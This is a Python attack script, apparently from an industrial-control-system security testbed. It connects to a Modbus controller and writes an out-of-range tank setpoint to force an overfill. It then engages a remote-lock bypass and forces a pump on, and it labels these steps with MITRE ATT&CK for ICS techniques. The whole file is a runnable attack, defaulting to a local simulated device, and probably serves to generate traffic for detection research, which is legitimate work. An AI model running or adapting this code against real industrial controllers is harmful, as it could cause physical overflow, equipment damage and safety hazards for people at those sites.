"""Attack 1 - Unauthorized command / parameter manipulation.

Drives the tank past its safe high limit by writing an out-of-range setpoint, then
seizes the pump directly via the remote-lock bypass. No valid operator would do this.

MITRE ATT&CK for ICS:
  T0836 Modify Parameter
  T0855 Unauthorized Command Message
  T0831 Manipulation of Control
"""
from __future__ import annotations

import argparse
import logging
import time

from _client import attacker_client

logger = logging.getLogger("gridwatch.attack.write")

HR_SETPOINT = 1
CO_PUMP_RUN = 0
CO_REMOTE_LOCK = 3

OVERFILL_SETPOINT = 1000  # 100% - far outside the legit 30-80% band


def run(host: str, port: int) -> None:
    c = attacker_client(host, port)
    logger.warning("writing out-of-range setpoint %.1f%% (overfill)", OVERFILL_SETPOINT / 10)
    c.write_register(address=HR_SETPOINT, value=OVERFILL_SETPOINT, slave=1)
    time.sleep(1)
    logger.warning("engaging remote_lock and forcing pump ON (bypassing control logic)")
    c.write_coil(address=CO_REMOTE_LOCK, value=True, slave=1)
    c.write_coil(address=CO_PUMP_RUN, value=True, slave=1)
    time.sleep(1)
    c.close()
    logger.warning("attack complete - tank will overfill toward the high alarm")


def main() -> None:
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=5020)
    args = p.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(asctime)s %(name)s %(levelname)s %(message)s")
    run(args.host, args.port)


if __name__ == "__main__":
    main()
